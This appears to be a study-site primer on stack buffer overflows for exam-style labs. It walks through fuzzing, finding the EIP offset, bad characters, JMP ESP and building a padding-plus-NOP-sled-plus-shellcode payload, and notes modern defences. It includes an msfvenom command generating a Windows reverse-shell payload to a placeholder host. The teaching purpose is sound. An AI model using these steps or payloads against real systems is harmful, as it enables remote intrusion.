---
title: Buffer overflow primer
parent: Concepts
---

# Buffer overflow primer
{: .no_toc }

The classic memory-corruption bug: write past the end of a buffer, overwrite the saved return address, and redirect the CPU into your own code. This is the mental model for the stack-based overflow that appears in exam-style boxes.

<details open markdown="block">
<summary>Contents</summary>
{: .text-delta }
1. TOC
{:toc}
</details>

---

{: .warning }
> Practise this only against software you own or deliberately vulnerable targets in a lab. Crashing or exploiting other people's services is illegal.

## The idea in one picture

A program reserves a fixed-size **buffer** on the stack for input. Just "above" that buffer sits the **saved return address** — where the CPU jumps back to when the current function finishes. If the program copies your input into the buffer *without checking the length*, you can write past the buffer and overwrite that return address.

```
  [ buffer (e.g. 64 bytes) ][ saved regs ][ return address ]
   AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA  BBBB  <-- you control this
                                                  ▲
                             overwrite it, and you choose where the CPU goes next
```

Point the return address at your own instructions (**shellcode**) and the program executes them — with its own privileges.

## The workflow

The exam-style process is mechanical once you've done it a few times:

### 1. Fuzz — find the crash

Send growing amounts of data until the service dies. Now you know it's overflowable.

```python
# grow the payload until the service stops responding
buf = b"A" * length   # 100, 200, 400, ...
```

### 2. Find the offset — locate the return address

Send a unique, non-repeating pattern so you can read *exactly* which 4 bytes landed in the instruction pointer (EIP).

```bash
msf-pattern_create -l 2000          # send this
msf-pattern_offset -l 2000 -q 42316f43  # EIP value → exact offset
```

### 3. Control EIP — prove it

Send `offset` bytes of padding, then `BBBB`. If EIP reads `42424242`, you own execution.

### 4. Find bad characters

Some bytes mangle the payload (null `\x00`, newline `\x0a`, …). Send all 256 bytes, compare memory, and exclude the ones that don't survive.

### 5. Find a JMP ESP — a reliable jump

You need a fixed address containing a `JMP ESP` (or equivalent) instruction, in a module *without* ASLR. The CPU hits it, jumps to the stack, and runs whatever's there — your shellcode.

```
!mona jmp -r esp -cpb "\x00\x0a"   # in Immunity Debugger
```

### 6. Generate shellcode and fire

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<ip> LPORT=443 \
  -b "\x00\x0a" -f python
```

Final payload: `padding + JMP_ESP_address + NOP sled + shellcode`. Catch the shell on your listener.

```
[ "A" * offset ][ addr of JMP ESP ][ \x90 * 16 (NOP sled) ][ shellcode ]
```

{: .lesson }
> The NOP sled (`\x90`) is a cushion: it doesn't matter if execution lands a few bytes early, the NOPs "slide" the CPU down into the shellcode. Small details like this — and the bad-char hunt — are what trip people up, not the concept.

## Why modern systems resist it

Real-world exploitation is far harder now because of layered defences:

- **DEP / NX** — the stack is marked non-executable, so raw shellcode on the stack won't run. Bypassed with **ROP** (chaining existing code snippets).
- **ASLR** — module addresses are randomised each run, so you can't hardcode a `JMP ESP`. Needs an info leak to defeat.
- **Stack canaries** — a secret value placed before the return address; if your overflow changes it, the program aborts.

The lab version strips these away so you learn the core mechanic. Understanding it is also what makes memory-safety bugs in *real* code — like the ones the [PQC project](../projects/pqc-vulnerability-assessor) hunts for — legible.
